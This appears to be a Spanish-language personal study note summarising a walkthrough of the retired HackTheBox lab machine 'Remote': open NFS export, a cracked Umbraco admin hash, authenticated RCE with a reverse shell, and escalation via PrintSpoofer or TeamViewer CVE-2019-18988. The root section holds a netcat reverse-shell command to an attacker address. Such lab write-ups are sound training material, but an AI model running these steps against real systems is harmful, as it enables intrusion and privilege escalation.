---
tipo: fuente
autor: "HackTheBox"
url: "https://app.hackthebox.com/machines/Remote"
formato: máquina
leido: 
aliases:
  - HTB Remote
  - Remote
tags:
  - dominio/web
  - plataforma/windows
---

# @htb-remote

## De qué va

Máquina **Remote** de HackTheBox (Windows, Fácil, retirada). Cadena **NFS → SYSTEM**: un export NFS abierto filtra la BD de Umbraco con un hash crackeable, la versión del CMS cae por **RCE autenticada**, y el privesc es **SeImpersonate** (PrintSpoofer) — con ruta alternativa por **TeamViewer**.

## Cadena en una línea

`showmount` → `/site_backups` NFS `(everyone)` → monto → `Umbraco.sdf` con `admin@htb.local` + hash SHA1 → `john Raw-SHA1` → `baconandcheese` → login Umbraco **7.12.4** → **RCE autenticada** (exploit público) → shell `iis apppool\defaultapppool` → `SeImpersonatePrivilege` → **PrintSpoofer** → `SYSTEM`. Alternativa: **TeamViewer 7** CVE-2019-18988 descifra `!R3m0te!`.

## Foothold — NFS, hash de Umbraco y RCE

> **Técnica:** [[MOC - Servicios de red]] · [[NFS - matriz de referencia]] · [[Cracking offline - matriz de referencia]] · [[Umbraco - RCE autenticada]]
>
> 1. `showmount -e` → `/site_backups` para `(everyone)`. `mount -t nfs ...` y entro al backup de Umbraco.
> 2. `strings App_Data/Umbraco.sdf | grep admin` → `admin@htb.local` + hash **SHA1** `b8be16...`. `john --format=Raw-SHA1 rockyou` → `baconandcheese`.
> 3. Login en `/umbraco`; versión **7.12.4** → RCE autenticada (exploit público, modifico el payload a una reverse Nishang en memoria).
> 4. **Confirma:** shell `iis apppool\defaultapppool`; `user.txt`.

^foothold

## Root — SeImpersonate (y TeamViewer alterno)

> **Técnica:** [[Enumeración de privesc Windows - matriz de referencia]] · [[SeImpersonate - familia Potato]] · [[TeamViewer - descifrado de contraseña (CVE-2019-18988)]]
>
> 1. `whoami /priv` → **SeImpersonatePrivilege**. `PrintSpoofer.exe -c ".\nc.exe 10.10.14.x 443 -e cmd"` → shell `SYSTEM`.
> 2. **Alterno (TeamViewer):** la key está en `HKLM\SOFTWARE\WOW6432Node\TeamViewer\Version7`. `(Get-ItemProperty .).SecurityPasswordAES` y descifro con K/IV fijos (CVE-2019-18988) → `!R3m0te!` (pass de `Administrator`).
> 3. **Confirma:** `root.txt`.

^root

## Qué me llevo

- [ ] Técnicas que alimenta este box → [[NFS - matriz de referencia]] · [[SeImpersonate - familia Potato]] · [[TeamViewer - descifrado de contraseña (CVE-2019-18988)]] (`probado:` → fecha real **solo si lo corrí**, `contexto: htb-remote`)
- [ ] Candidato a fila de matriz (`[[Enumeración de privesc Windows - matriz de referencia]]`): **SeImpersonate → PrintSpoofer/Potato** (recurre con [[@htb-jerry]] y otros IIS/MSSQL).
- [ ] Candidato a zettel: **TeamViewer 7 password decrypt** (CVE-2019-18988, K/IV estáticos en registro). Enlace naranja arriba.

## Notas

NFS en Windows es la rareza que delata el box: export `(everyone)` = lectura del backup completo. El `.sdf` de Umbraco guarda el hash de admin. Dos privescs válidos: **SeImpersonate** (el más universal para cuentas de servicio IIS/MSSQL) y **TeamViewer** con su clave AES publicada — guardar ambos porque aparecen por separado en otros boxes.
